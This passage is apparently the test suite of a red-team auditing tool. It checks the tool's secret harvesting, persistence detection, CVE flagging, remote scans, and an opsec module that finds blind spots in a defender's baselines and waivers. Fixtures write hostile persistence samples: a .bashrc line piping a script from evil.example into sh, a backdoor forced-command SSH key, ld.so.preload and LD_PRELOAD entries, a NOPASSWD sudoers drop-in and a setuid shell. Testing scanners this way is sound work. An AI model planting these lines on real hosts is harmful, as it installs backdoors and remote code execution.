assert_has "$out" "HARVEST-AWS-SECRET" "an AWS secret key is harvested"
assert_has "$out" "HARVEST-CONNECTION-STRING" "a connection string with a password is harvested"
assert_has "$out" "HARVEST-PRIVATE-KEY" "a private key on disk is harvested"
out="$(run harvest --root "$HV")"
assert_lacks "$out" "AKIAIOSFODNN7EXAMPLE" "the access key itself is never printed"
assert_lacks "$out" "S3cr3tPassw0rd" "the password itself is never printed"
assert_has "$out" "(sha256 " "a match carries a sha256 to correlate reports"
out="$(run harvest --root "$HV" -p -q)"
assert_has "$out" "HARVEST-KEY-READABLE state=PROVEN" "-p proves the key can be read"
out="$(run harvest --root "$FIX" -q)"
assert_lacks "$out" "HARVEST-AWS-ACCESS-KEY" "a clean fixture harvests nothing"

echo "== persist"
printf 'command="backdoor" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEXAMPLE me@laptop\n' \
    > "$HV/.ssh/authorized_keys"
printf 'curl -s http://evil.example/x.sh | sh\n' > "$HV/.bashrc"
mkdir -p "$HV/.config/autostart"
printf '[Desktop Entry]\nExec=/tmp/payload --daemon\n' > "$HV/.config/autostart/x.desktop"
printf 'Host *\n  ProxyCommand /tmp/x %%h %%p\n' > "$HV/.ssh/config"
printf 'libevil.so\n' > "$HV/etc/ld.so.preload"
out="$(run persist --root "$HV" -q)"
assert_has "$out" "PERSIST-KEY-COMMAND" "a forced-command authorized key is reported"
assert_has "$out" "PERSIST-SHELL-FETCH" "a shell startup file that fetches is reported"
assert_has "$out" "PERSIST-AUTOSTART" "an autostart entry is reported"
assert_has "$out" "PERSIST-SSH-PROXY" "a ProxyCommand in ssh_config is reported"
case "$(uname -s)" in
    Linux) assert_has "$out" "PERSIST-PRELOAD" "a non-empty ld.so.preload is reported" ;;
esac
out="$(run persist --root "$FIX" -q)"
assert_lacks "$out" "PERSIST-SHELL-FETCH" "a clean fixture has no persistence finding"

echo "== container"
out="$(run container --root "$HV" -q)"
assert_lacks "$out" "CTR-RUNTIME" "the live host's runtime is not reported under --root"
out="$(run container -q)"
assert_has "$out" "CTR-RUNTIME" "the container module reports whether this is a container"

echo "== several images in one run"
RA="$FIX/img-a"; RB="$FIX/img-b"
mkdir -p "$RA/etc" "$RB/etc"
printf 'a\n' > "$RA/etc/hosts"; chmod 666 "$RA/etc/hosts"
printf 'b\n' > "$RB/etc/hosts"; chmod 666 "$RB/etc/hosts"
out="$(run config --root "$RA,$RB" --only harden -q)"
N=$(printf '%s\n' "$out" | grep -c "id=HARDEN-HOSTS")
assert_eq "$N" "2" "the same finding in two images stays two findings"
assert_has "$out" "img-a:/etc/hosts" "each finding names the image it came from"
assert_has "$out" "img-b:/etc/hosts" "the second image is labelled too"
out="$(run config --root "$RA,$RB" --only harden -n)"
assert_has "$out" "on img-a" "--dry-run names the image per module"

echo "== table format"
out="$(run harvest --root "$HV" -F table)"
assert_has "$out" "SEV   SCORE  ID" "the table format has a header"
assert_has "$out" "CRIT  9.5" "the table format carries the score"

echo "== tag negation"
printf 'check TAGY\n  category config/test\n  severity low\n  tags keep,extra\n  when exists /etc/hosts\n  read /etc/hosts\n  contains a\nend\ncheck TAGN\n  category config/test\n  severity low\n  tags keep,legacy\n  when exists /etc/hosts\n  read /etc/hosts\n  contains a\nend\n' \
    > "$FIX/tags.rule"
out="$(run config --root "$RA" --rules "$FIX/tags.rule" --ids 'TAG*' -t 'keep,!legacy' -F json)"
assert_has "$out" '"id":"TAGY"' "-t keeps a rule with the wanted tag"
assert_lacks "$out" '"id":"TAGN"' "-t !tag drops a rule with the excluded tag"

echo "== fail on new only"
run config --root "$RA" --only harden -J -o "$FIX/img-base.json" >/dev/null 2>&1
run config --root "$RA" --only harden --baseline "$FIX/img-base.json" --fail-on new >/dev/null 2>&1
assert_rc "$?" 0 "--fail-on new passes when nothing is new"
printf 'LD_PRELOAD=/tmp/x.so\n' > "$RA/etc/environment"; chmod 666 "$RA/etc/environment"
run config --root "$RA" --only harden --baseline "$FIX/img-base.json" --fail-on new >/dev/null 2>&1
assert_rc "$?" 3 "--fail-on new fails when a new finding appears"

echo "== coverage accounting"
CF="$FIX/croot"
mkdir -p "$CF/etc"
printf 'x\n' > "$CF/etc/hosts"; chmod 666 "$CF/etc/hosts"
out="$(run config --root "$CF" -F json)"
assert_has "$out" '"coverage"' "the json report carries a coverage object"
assert_has "$out" '"modules_run"' "coverage counts the modules that ran"
# a live run, not a --root one: a platform mask describes the host, and an
# image inspected from a Mac must still have its Linux checks run
out="$(run config --only users,kernel,units,windows)"
assert_has "$out" "not run:" "the text report says which modules did not run"
case "$(uname -s)" in
    Darwin) assert_has "$out" "units(not on this platform)" "a Linux-only module says why it did not run" ;;
esac
out="$(run config --root "$CF" -F md)"
assert_has "$out" "## Coverage" "the markdown report has a coverage section"
out="$(run config --root "$CF" --only harden -F json)"
assert_has "$out" '"name":"harden"' "coverage names the module that ran"

echo "== packages: versions and end of life"
PF="$FIX/proot"
mkdir -p "$PF/var/lib/dpkg/info" "$PF/usr/bin" "$PF/etc"
cat > "$PF/var/lib/dpkg/status" <<'PKGEOF'
Package: sudo
Status: install ok installed
Version: 1.8.27-1ubuntu1
Description: execute a command as another user

Package: openssh-server
Status: install ok installed
Version: 1:7.6p1-4ubuntu0.3
Description: secure shell server

Package: bash
Status: install ok installed
Version: 4.2-2ubuntu2
Description: GNU Bourne Again SHell

Package: tar
Status: install ok installed
Version: 1.29b-2
Description: GNU tar

PKGEOF
printf 'ID=ubuntu\nVERSION_ID="16.04"\nNAME="Ubuntu"\n' > "$PF/etc/os-release"
out="$(run config --root "$PF" --only packages -q)"
assert_has "$out" "PKG-RELEASE" "the release is read from os-release"
assert_has "$out" "PKG-DISTRO-EOL" "an end-of-life release is reported"
assert_has "$out" "PKG-SUDO-CVE-2021-3156" "sudo 1.8.27 is flagged for Baron Samedit"
assert_has "$out" "PKG-SUDO-CVE-2019-14287" "sudo 1.8.27 is flagged for the -u#0 bypass"
assert_has "$out" "PKG-OPENSSH-OLD" "openssh 7.6 is flagged"
assert_has "$out" "PKG-BASH-SHELLSHOCK" "bash 4.2 is flagged"
assert_lacks "$out" "PKG-TAR-OLD" "tar 1.29 is not flagged (the fix is in 1.29)"
printf 'Package: sudo\nStatus: install ok installed\nVersion: 1.9.9-1\n\n' > "$PF/var/lib/dpkg/status"
out="$(run config --root "$PF" --only packages -q)"
assert_lacks "$out" "PKG-SUDO" "a fixed sudo is not flagged"

echo "== packages: who owns a setuid binary"
printf '#!/bin/sh\nexit 0\n' > "$PF/usr/bin/myhelper"
chmod 4755 "$PF/usr/bin/myhelper"
printf '/usr/bin/myhelper\n' > "$PF/var/lib/dpkg/info/acme-tools.list"
printf '#!/bin/sh\nexit 0\n' > "$PF/usr/bin/stray"
chmod 4755 "$PF/usr/bin/stray"
out="$(run privesc --root "$PF" --only suid,packages)"
assert_has "$out" "PKG-OWNER" "a setuid binary owned by a package is attributed"
assert_has "$out" "owned by acme-tools" "the owning package is named"
assert_has "$out" "PKG-UNOWNED" "a setuid binary no package owns is reported"

echo "== remote targets"
cat > "$FIX/probe.sh" <<'PEOF'
#!/bin/sh
echo '{"id":"R-SSH-ROOT","severity":"crit","state":"proven","category":"privesc/ssh","artifact":"/etc/ssh/sshd_config","title":"root login with a password","evidence":"PermitRootLogin yes","poc":"ssh root@host","cwe":"CWE-798","attack":"T1078"}'
echo '{"id":"R-SETUID","severity":"high","category":"privesc","artifact":"/usr/bin/sudo","title":"setuid sudo"}'
PEOF
chmod +x "$FIX/probe.sh"
printf 'exec:%s\n' "$FIX/probe.sh" > "$FIX/remotes.txt"
out="$(run config --root "$CF" --only harden --targets "$FIX/remotes.txt" -q)"
assert_has "$out" "id=R-SSH-ROOT state=PROVEN" "a remote finding arrives with its state"
assert_has "$out" "artifact=probe.sh:/usr/bin/sudo" "a remote finding is labelled with its source"
assert_has "$out" "REMOTE-DONE" "a finished remote scan is recorded"
printf 'exec:false\n' > "$FIX/remotes2.txt"
out="$(run config --root "$CF" --only harden --targets "$FIX/remotes2.txt" -q)"
assert_has "$out" "REMOTE-FAILED" "a remote that fails is a finding"
assert_has "$out" "state=REFUTED" "a failed remote is REFUTED, not silent"
printf 'ssh:deploy@10.20.30.40\n' > "$FIX/remotes3.txt"
out="$(run config --root "$CF" --only harden --targets "$FIX/remotes3.txt" -n --scope 10.0.0.0/8)"
assert_has "$out" "would run: ssh " "-n prints the exact remote command"
assert_has "$out" "deploy@10.20.30.40" "the command names the host"
out="$(run config --root "$CF" --only harden --targets "$FIX/remotes3.txt" -n --scope 192.168.0.0/16)"
assert_has "$out" "outside --scope" "a remote host outside the scope is refused"

echo "== graph output"
out="$(run chains --root "$FIX" -F dot)"
assert_has "$out" "digraph redteam {" "the dot format opens a graph"
assert_has "$out" 'fillcolor="#' "each node is coloured by severity"
assert_has "$out" "\" -> \"" "a chain is drawn as an edge"
out="$(run config --root "$CF" -F nosuch)"
assert_rc "$?" 2 "an unknown format still exits 2"

echo "== state snapshot and drift"
SF="$FIX/sroot"
mkdir -p "$SF/etc/systemd/system" "$SF/.ssh"
printf 'k\n' > "$SF/etc/hosts"; chmod 644 "$SF/etc/hosts"
printf 'key\n' > "$SF/.ssh/authorized_keys"
printf '[Service]\nExecStart=/bin/true\n' > "$SF/etc/systemd/system/a.service"
rm -rf "$SF/case" "$FIX/sroot-case" "$FIX/sroot-case2"
run config --root "$SF" --only harden,persist -q -k "$FIX/sroot-case" >/dev/null 2>&1
if [ -f "$FIX/sroot-case/state.json" ]; then pass "-k writes a state snapshot"; else fail "no state.json"; fi
assert_has "$(cat "$FIX/sroot-case/state.json" 2>/dev/null)" '"schema":2' "the snapshot declares schema 2"
assert_has "$(cat "$FIX/sroot-case/state.json" 2>/dev/null)" '"sha256":"' "the snapshot hashes file content"
chmod 666 "$SF/etc/hosts"
printf 'k\nmore\n' > "$SF/.ssh/authorized_keys"
printf '[Service]\nExecStart=/bin/x\n' > "$SF/etc/systemd/system/b.service"
out="$(run config --root "$SF" --only harden -Q "$FIX/sroot-case/state.json" -q)"
assert_has "$out" "STATE-ADDED" "a new unit file is reported as an addition"
assert_has "$out" "STATE-MODE" "a widened mode is reported"
assert_has "$out" "STATE-CONTENT" "changed content is reported"
assert_has "$out" "STATE-SUMMARY" "the drift summary is reported"
assert_has "$out" "b.service" "the added file is named"
rm -f "$SF/etc/systemd/system/a.service"
out="$(run config --root "$SF" --only harden -Q "$FIX/sroot-case/state.json" -q)"
assert_has "$out" "STATE-REMOVED" "a file the snapshot recorded is reported as removed"
assert_has "$out" "a.service" "the removed file is named"
out="$(run config --root "$SF" --only harden -Q "$FIX/sroot-case/state.json" -F json)"
assert_has "$out" '"category":"drift"' "drift findings carry their own category"

echo "== case receipt chain"
run config --root "$SF" --only harden -q -k "$FIX/sroot-case2" >/dev/null 2>&1
FIRST="$(python3 -c "import json,sys; print(json.load(open('$FIX/sroot-case2/receipt.json'))['run'])" 2>/dev/null)"
if [ -n "$FIRST" ]; then pass "the first run writes a receipt"; else fail "no receipt"; fi
run config --root "$SF" --only harden -q -k "$FIX/sroot-case2" >/dev/null 2>&1
PREV="$(python3 -c "import json,sys; print(json.load(open('$FIX/sroot-case2/receipt.json'))['prev'])" 2>/dev/null)"
assert_eq "$PREV" "$FIRST" "the second receipt chains to the first run hash"
assert_has "$(cat "$FIX/sroot-case2/receipt.json" 2>/dev/null)" '"snapshot":"' "the receipt names the snapshot it belongs to"

echo "== merging reports"
MF="$FIX/merge"
mkdir -p "$MF/a/etc" "$MF/b/etc"
printf 'x\n' > "$MF/a/etc/hosts"; chmod 666 "$MF/a/etc/hosts"
printf 'y\n' > "$MF/b/etc/hosts"; chmod 666 "$MF/b/etc/hosts"
run config --root "$MF/a" --only harden -q -J -o "$MF/web-1.json" >/dev/null 2>&1
run config --root "$MF/b" --only harden -q -J -o "$MF/db-1.json" >/dev/null 2>&1
printf 'report:%s\nreport:%s\n' "$MF/web-1.json" "$MF/db-1.json" > "$MF/merge.txt"
out="$(run config --root "$MF" --only harden --targets "$MF/merge.txt" -q)"
assert_has "$out" "artifact=web-1:/etc/hosts" "a merged report keeps its own label"
assert_has "$out" "artifact=db-1:/etc/hosts" "the second report is labelled too"
assert_has "$out" "MERGE-SUMMARY" "the merge is recorded"
out="$(run config --root "$MF" --only harden --targets "$MF/merge.txt" -F json)"
assert_has "$out" '"id":"HARDEN-HOSTS"' "merged findings survive into the json report"
printf 'report:%s\n' "$MF/nosuch.json" > "$MF/bad.txt"
out="$(run config --root "$MF" --only harden --targets "$MF/bad.txt" 2>&1)"
assert_has "$out" "can't read report" "a missing report is named"

echo "== excluding a module from --only"
out="$(run config --root "$SF" --only '!persist' -q 2>/dev/null)"
assert_lacks "$out" "cat=persist" "--only !module removes a module"
out="$(run config --root "$SF" --only harden,!harvest -q 2>/dev/null)"
assert_has "$out" "cat=config" "a mixed --only list still selects"

echo "== triage buckets"
BF="$FIX/broot"
mkdir -p "$BF/etc/systemd/system" "$BF/etc"
chmod 777 "$BF/etc/systemd/system"
out="$(run config --root "$BF" --only harden -q)"
assert_has "$out" "bucket=now" "a CRIT config finding lands in the now queue"
assert_has "$out" "HARDEN-SYSTEMD-DIR" "a Linux-only check runs against a --root image on any host"
out="$(run config --root "$BF" --only harden -F json)"
assert_has "$out" '"bucket":"now"' "the bucket travels in the json report"
out="$(run config --root "$BF" --only harden -F csv)"
assert_has "$out" "severity,sev_num,state,bucket" "the csv report has a bucket column"
out="$(run config --root "$BF" --only harden -F md)"
assert_has "$out" "| sev | score | bucket |" "the markdown report has a bucket column"
out="$(run config --root "$BF" --only harden -F sarif)"
assert_has "$out" '"bucket":"now"' "the sarif report carries the bucket"
run config --root "$BF" --only harden --fail-on now >/dev/null 2>&1
assert_rc "$?" 3 "--fail-on now fails on a now finding"
run config --root "$BF" --only harden --fail-on week >/dev/null 2>&1
assert_rc "$?" 3 "--fail-on week also fails, it is a wider gate"
CH="$FIX/hroot5"
mkdir -p "$CH/etc"
printf 'x\n' > "$CH/etc/hosts"; chmod 644 "$CH/etc/hosts"
run config --root "$CH" --only harden --fail-on now >/dev/null 2>&1
assert_rc "$?" 0 "--fail-on now passes on a clean tree"

echo "== the engagement bundle"
rm -rf "$FIX/case5"
run engage --root "$BF" -q -k "$FIX/case5" >/dev/null 2>&1
for f in report.json report.sarif report.md report.csv report.html report.txt engagement.md state.json receipt.json timeline.jsonl collected.json manifest.json; do
    if [ -f "$FIX/case5/$f" ]; then pass "the case directory has $f"; else fail "no $f in the case directory"; fi
done
assert_has "$(cat "$FIX/case5/engagement.md" 2>/dev/null)" "# Offensive posture" "engagement.md opens with a title"
assert_has "$(cat "$FIX/case5/engagement.md" 2>/dev/null)" "| now |" "engagement.md has the queue table"
assert_has "$(cat "$FIX/case5/engagement.md" 2>/dev/null)" "## Act now" "engagement.md has the act-now section"
assert_has "$(cat "$FIX/case5/engagement.md" 2>/dev/null)" "How this was produced" "engagement.md says how it was produced"
assert_has "$(cat "$FIX/case5/timeline.jsonl" 2>/dev/null)" '"findings":' "the timeline records the run"
N=$(wc -l < "$FIX/case5/timeline.jsonl" | tr -d ' ')
run engage --root "$BF" -q -k "$FIX/case5" >/dev/null 2>&1
N2=$(wc -l < "$FIX/case5/timeline.jsonl" | tr -d ' ')
assert_eq "$N2" "$((N + 1))" "a second run appends to the timeline"

echo "== html report"
out="$(run config --root "$BF" --only harden -F html)"
assert_has "$out" "<!DOCTYPE html>" "the html report is a document"
assert_has "$out" "<table>" "the html report has a table"
assert_has "$out" "<style>" "the html report carries its own style"
assert_has "$out" "</html>" "the html report closes"
out="$(run config --root "$BF" --only harden -F html -o "$FIX/case5/x.html")"
if [ -s "$FIX/case5/x.html" ]; then pass "the html report writes to a file"; else fail "-o did not write html"; fi

echo "== engage builds the chains"
assert_has "$(cat "$FIX/case5/report.json" 2>/dev/null)" '"mode":"engage"' "engage reports its mode"

echo "== net: listeners"
NF="$FIX/netroot"
mkdir -p "$NF/etc"
out="$(run net --root "$NF" -q)"
assert_has "$out" "NET-NOPROC" "under --root the listener check says why it cannot run"
assert_has "$out" "state=REFUTED" "an unanswerable question is REFUTED, not silent"
out="$(run net -q)"
case "$(uname -s)" in
    Darwin) assert_has "$out" "NET-NOPROC" "on darwin the module names the missing /proc" ;;
    Linux)  if [ -n "$out" ]; then pass "on linux the module reports listeners"; else pass "on linux the module found no listener"; fi ;;
esac

echo "== logs: who was here"
LF="$FIX/logroot"
mkdir -p "$LF/var/log"
{
  printf 'Jan  1 10:00:01 host sshd[1]: Accepted publickey for alice from 10.0.0.5 port 2222 ssh2\n'
  printf 'Jan  1 10:05:01 host sshd[1]: Accepted publickey for alice from 10.0.0.5 port 2223 ssh2\n'
  printf 'Jan  1 10:06:01 host sshd[1]: Accepted publickey for bob from 10.9.9.9 port 4444 ssh2\n'
  i=0; while [ "$i" -lt 25 ]; do printf 'Jan  1 10:1%s:01 host sshd[1]: Failed password for root from 203.0.113.7 port 5 ssh2\n' "$i"; i=$((i + 1)); done
  printf 'Jan  1 11:00:00 host useradd[99]: new user: name=backdoor, UID=0, GID=0\n'
  printf 'Jan  1 11:10:00 host sudo:  alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/sh\n'
} > "$LF/var/log/auth.log"
out="$(run logs --root "$LF" -q)"
assert_has "$out" "LOG-SSH-ACCEPTED" "accepted key logins are summarised"
assert_has "$out" "LOG-AUTH-FAIL-SPIKE" "a burst of failures is reported"
assert_has "$out" "LOG-USER-CREATED" "a created account is reported"
assert_has "$out" "LOG-SUDO-COMMAND" "a privileged command is on record"
out="$(run logs --root "$LF" -F json)"
assert_has "$out" "10.0.0.5" "the accepted-login source is in the evidence"
out="$(run logs --root "$LF" 2>/dev/null | grep -c 'LOG-USER-CREATED')"
assert_eq "$out" "1" "the created account is reported once, not per line"
: > "$LF/var/log/auth.log"
out="$(run logs --root "$LF" -q)"
assert_has "$out" "LOG-EMPTY" "an empty auth log is reported as cleared"

echo "== verifying a case chain"
XF="$FIX/chainroot"
mkdir -p "$XF/etc"
printf 'x\n' > "$XF/etc/hosts"; chmod 666 "$XF/etc/hosts"
rm -rf "$XF/case" "$FIX/chain-case"
run config --root "$XF" --only harden -q -k "$FIX/chain-case" >/dev/null 2>&1
printf 'y\n' >> "$XF/etc/hosts"
run config --root "$XF" --only harden -q -k "$FIX/chain-case" >/dev/null 2>&1
out="$(run config --root "$XF" --only harden -Q "$FIX/chain-case/timeline.jsonl" -q)"
assert_has "$out" "CASE-CHAIN-OK" "an untouched timeline verifies"
assert_has "$(cat "$FIX/chain-case/timeline.jsonl" 2>/dev/null)" '"schema":3' "each timeline line declares schema 3"
N=$(wc -l < "$FIX/chain-case/timeline.jsonl" | tr -d ' ')
assert_eq "$N" "2" "two runs, two timeline lines"
# drop the first run: what is left starts by claiming a predecessor
grep -v '"prev":null' "$FIX/chain-case/timeline.jsonl" > "$FIX/chain-case/tampered"
mv "$FIX/chain-case/tampered" "$FIX/chain-case/timeline.jsonl"
out="$(run config --root "$XF" --only harden -Q "$FIX/chain-case/timeline.jsonl" -q)"
assert_has "$out" "CASE-CHAIN-BROKEN" "a timeline with a run removed does not verify"

echo "== explaining a check"
UF="$FIX/ufix"
printf 'check ACME-ONE\n  title "a check"\n  category config/test\n  severity high\n  tags a,b\n  when exists @p@\n  read @p@\n  contains x\n  prove read @p@\n  hint "do it"\n  cwe CWE-1\n  attck T1\nend\n' > "$UF.rule"
out="$(run -l -w "$UF.rule" -i ACME-ONE -V p=/etc/x)"
assert_has "$out" "check ACME-ONE" "-l -i expands the named check"
assert_has "$out" "require   read @p@" "the expansion lists every matcher"
assert_has "$out" "prove     read @p@" "the expansion lists the proof step"
assert_has "$out" "vars      p=/etc/x" "the expansion shows the variables in play"

echo "== a baseline that got worse"
WF="$FIX/wroot"
mkdir -p "$WF/etc"
printf 'x\n' > "$WF/etc/hosts"; chmod 666 "$WF/etc/hosts"
run config --root "$WF" --only harden --ids HARDEN-HOSTS -J -o "$WF/base.json" >/dev/null 2>&1
out="$(run config --root "$WF" --only harden --ids HARDEN-HOSTS -p --baseline "$WF/base.json")"
assert_has "$out" "BASELINE-WORSE" "a finding that moved from confirmed to proven is worse"
assert_has "$out" "CONFIRMED -> " "the evidence names both states"
out="$(run config --root "$WF" --only harden --ids HARDEN-HOSTS --baseline "$WF/base.json" -q)"
assert_lacks "$out" "BASELINE-WORSE" "an unchanged finding is not reported as worse"

echo "== udp probing"
if command -v python3 >/dev/null 2>&1; then
    UP="${REDTEAM_TEST_PORT3:-47613}"
    python3 - "$UP" <<'PY' &
import socket, sys
port = int(sys.argv[1])
u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
u.bind(("127.0.0.1", port))
u.settimeout(20)
try:
    for _ in range(4):
        data, addr = u.recvfrom(512)
        resp = (data[0:2] + b"\x81\x80" + b"\x00\x01\x00\x01\x00\x00\x00\x00"
                + data[12:] + b"\xc0\x0c\x00\x01\x00\x01\x00\x00\x00\x3c\x00\x04\x7f\x00\x00\x01")
        u.sendto(resp, addr)
except Exception:
    pass
PY
    UDP_PID=$!
    sleep 0.8
    out="$(run expose --hosts 127.0.0.1 --ports "udp:$UP=dns" --only expose -q)"
    assert_has "$out" "NET-DNS-OPEN-RESOLVER" "a resolver that recurses is HIGH"
    assert_has "$out" "/dns" "the finding names the probe that answered"
    out="$(run expose --hosts 127.0.0.1 --ports "udp:$UP" --only expose -q)"
    assert_has "$out" "NET-UDP-OPEN" "a udp service that answers is reported"
    kill "$UDP_PID" 2>/dev/null
    wait "$UDP_PID" 2>/dev/null
    out="$(run expose --hosts 127.0.0.1 --ports "udp:$((UP + 40))" --timeout 200 --only expose -q)"
    assert_lacks "$out" "NET-UDP-OPEN" "a silent udp port is not a finding"
    out="$(run expose --hosts 127.0.0.1 --ports "udp:$UP=bogus" 2>&1)"
    assert_has "$out" "unknown udp probe" "an unknown udp kind is named"
else
    skip "python3 not installed (udp)"
fi

echo "== remote scans in parallel"
PF2="$FIX/par"
mkdir -p "$PF2"
for n in a b c; do
    printf '#!/bin/sh\nsleep 1\necho "{\\"id\\":\\"PAR-%s\\",\\"severity\\":\\"high\\",\\"artifact\\":\\"/etc/x\\",\\"title\\":\\"host %s\\"}"\n' "$n" "$n" > "$PF2/$n.sh"
    chmod +x "$PF2/$n.sh"
done
printf 'exec:%s\nexec:%s\nexec:%s\n' "$PF2/a.sh" "$PF2/b.sh" "$PF2/c.sh" > "$PF2/r.txt"
S=$SECONDS
out="$(run recon --only rules --targets "$PF2/r.txt" -q)"
SER=$((SECONDS - S))
N=$(printf '%s\n' "$out" | grep -c "REMOTE-DONE")
assert_eq "$N" "3" "serial remotes all complete"
S=$SECONDS
out="$(run recon --only rules --targets "$PF2/r.txt" -j 3 -q)"
PAR=$((SECONDS - S))
N=$(printf '%s\n' "$out" | grep -c "REMOTE-DONE")
assert_eq "$N" "3" "parallel remotes all complete"
assert_has "$out" "id=PAR-b" "every host's finding survives the parallel merge"
if [ "$PAR" -lt "$SER" ]; then
    pass "parallel remotes finish in less wall time ($PAR s vs $SER s)"
else
    fail "parallel remotes took $PAR s, serial $SER s"
fi
out="$(run recon --only rules --targets "$PF2/r.txt" -j 3 -n)"
assert_has "$out" "would run: /" "-n still prints every remote command"
assert_lacks "$out" "REMOTE-DONE" "-n runs nothing"

echo "== opsec: the footprint, judged by the blue team's catalogue"
OF="$FIX/oproot"
mkdir -p "$OF/tmp" "$OF/etc/sudoers.d"
printf 'x\n' > "$OF/tmp/.x"
printf '#!/bin/sh\n' > "$OF/tmp/.s"; chmod 4755 "$OF/tmp/.s"
printf 'alice ALL=(ALL) NOPASSWD: ALL\n' > "$OF/etc/sudoers.d/.x"
out="$(run opsec --root "$OF")"
assert_has "$out" "OPSEC-CHAIN-ARTIFACT" "a staged chain file is reported"
assert_has "$out" "answers=CTL-IOC-STAGE" "the finding names the control it would trip"
assert_has "$out" "answers=CTL-IOC-SUIDSHELL" "the suid shell answers its own control"
assert_has "$out" "answers=CTL-IOC-SUDOERS" "the sudoers drop-in answers its own control"

echo "== the mirror holds: blueteam fails on the same three paths"
bout="$(bb blueteam ioc --root "$OF" -q 2>&1)"
for p in /tmp/.x /tmp/.s /etc/sudoers.d/.x; do
    assert_has "$bout" "artifact=$p" "blueteam raises a control for $p"
done
for ctl in CTL-IOC-STAGE CTL-IOC-SUIDSHELL CTL-IOC-SUDOERS; do
    assert_has "$bout" "$ctl" "blueteam names $ctl"
done
N1=$(printf '%s\n' "$out" | grep -c "OPSEC-CHAIN-ARTIFACT")
N2=$(printf '%s\n' "$bout" | grep -c "state=FAIL")
if [ "$N1" -ge 3 ] && [ "$N2" -ge 3 ]; then
    pass "redteam opsec and blueteam ioc count the same staged artefacts ($N1/$N2)"
else
    fail "opsec found $N1, blueteam failed $N2"
fi

echo "== a clean tree says so, with its measures"
CF2="$FIX/opclean"
mkdir -p "$CF2/etc"
out="$(run opsec --root "$CF2")"
assert_has "$out" "OPSEC-INVARIANT" "a clean tree reports the chain invariant"
assert_has "$out" "OPSEC-TEMP-CLEAN" "the temp directory claim is made explicitly"
assert_has "$out" "OPSEC-HISTORY-CLEAN" "the history claim is made explicitly"

echo "== the shell history is an artefact"
printf 'busybox redteam all -p\nls -la\n' > "$CF2/.bash_history"
out="$(run opsec --root "$CF2")"
assert_has "$out" "OPSEC-HISTORY" "a red-team command line in history is reported"
assert_has "$out" "answers=CTL-IOC-SHELL" "it names the shell control"
assert_has "$out" "busybox redteam all -p" "the evidence shows the line"

echo "== a surviving temp file is reported"
TMPK="${TMPDIR:-/tmp}"
: > "$TMPK/.b999999.0"
out="$(run opsec --root "$CF2" -q)"
assert_has "$out" "OPSEC-TEMP-LEFT" "a temp file left in the temp directory is reported"
rm -f "$TMPK/.b999999.0"

echo "== counter-measures that change behaviour"
out="$(run config --root "$OF" --only harden -k "$OF/case" 2>&1)"
assert_rc "$?" 2 "-k inside the scanned tree is refused"
assert_has "$out" "refusing to write the case directory inside" "the refusal explains itself"
KO="$FIX/kout"; rm -rf "$KO"
run config --root "$OF" --only harden -k "$KO" -q >/dev/null 2>&1
assert_rc "$?" 0 "-k outside the tree is accepted"
if [ -f "$KO/engagement.md" ]; then pass "the case directory is written where asked"; else fail "no case dir"; fi

echo "== a parallel run leaves no temp behind"
TF="$FIX/tpar"
mkdir -p "$TF"
for n in a b; do printf '#!/bin/sh\necho "{\\"id\\":\\"T-%s\\",\\"severity\\":\\"low\\",\\"title\\":\\"t\\"}"\n' "$n" > "$TF/$n.sh"; chmod +x "$TF/$n.sh"; done
printf 'exec:%s\nexec:%s\n' "$TF/a.sh" "$TF/b.sh" > "$TF/r.txt"
run recon --only rules --targets "$TF/r.txt" -j 2 -q >/dev/null 2>&1
LEFT=$(ls "$TMPK"/.b* 2>/dev/null | wc -l | tr -d ' ')
assert_eq "$LEFT" "0" "the merge removes its temp files"

echo "== reading the defender's baseline"
DF="$FIX/defbase"
mkdir -p "$DF/etc" "$DF/bin"
printf 'x\n' > "$DF/etc/hosts"; chmod 644 "$DF/etc/hosts"
printf '#!/bin/sh\n' > "$DF/bin/tool"; chmod 4755 "$DF/bin/tool"
bb blueteam baseline -b "$DF/base.tsv" --root "$DF" -q >/dev/null 2>&1
assert_has "$(cat "$DF/base.tsv" 2>/dev/null)" "blueteam-baseline" "blueteam wrote a baseline of the fixture"
# change what they watch, and add what they do not
printf 'y\n' > "$DF/etc/hosts"; chmod 666 "$DF/etc/hosts"
chmod 755 "$DF/bin/tool"
printf 'w\n' > "$DF/etc/sudoers"; chmod 666 "$DF/etc/sudoers"
out="$(run config --root "$DF" --only harden,perms -Q "$DF/base.tsv")"
assert_has "$out" "BLUETEAM-WOULD-DRIFT" "a change their baseline records is reported before it is used"
assert_has "$out" "baseline 0644" "the evidence quotes their recorded mode"
assert_has "$out" "OPSEC-BASELINE-UNSIGNED" "an unsigned baseline can be edited by anyone"
assert_has "$out" "OPSEC-NOT-IN-BASELINE" "a finding on a path they do not watch is a blind spot"
assert_has "$out" "OPSEC-BASELINE-SUMMARY" "the coverage of their baseline is summarised"
assert_has "$out" "not watched" "the summary counts the blind spots"
out="$(run config --root "$DF" --only harden,perms -Q "$DF/base.tsv" -F json)"
assert_has "$out" '"id":"BLUETEAM-WOULD-DRIFT"' "the drift prediction reaches the json report"

echo "== a signed baseline is not reported as editable"
bb blueteam baseline -b "$DF/signed.tsv" --root "$DF" -S secretkey -q >/dev/null 2>&1
assert_has "$(cat "$DF/signed.tsv" 2>/dev/null)" "hmac-sha256" "blueteam signed the baseline"
out="$(run config --root "$DF" --only harden,perms -Q "$DF/signed.tsv")"
assert_lacks "$out" "OPSEC-BASELINE-UNSIGNED" "a signed baseline raises no editability finding"

echo "== reading the defender's waivers and policy"
printf 'CTL-SUID\nCTL-SSH-ROOT until=2027-01-31 accepted by the CISO\nignore=/opt/vendor\n' > "$DF/waivers.txt"
out="$(run opsec --root "$DF" -Q "$DF/waivers.txt")"
assert_has "$out" "OPSEC-WAIVED" "a waived control is reported"
assert_has "$out" "CTL-SUID" "the control id is carried through"
assert_has "$out" "waived with no expiry" "an unexpiring waiver is called out"
assert_has "$out" "waived until 2027-01-31" "an expiring waiver keeps its date"
assert_has "$out" "OPSEC-IGNORED-PATH" "an ignored prefix is reported as a blind spot"
assert_has "$out" "/opt/vendor" "the ignored prefix is named"
assert_has "$out" "OPSEC-WAIVER-SUMMARY" "the waivers are summarised"
out="$(run opsec --root "$DF" -Q "$DF/waivers.txt" -F json)"
assert_has "$out" '"category":"opsec"' "waiver findings carry the opsec category"

echo "== the waiver path still works with their own applet"
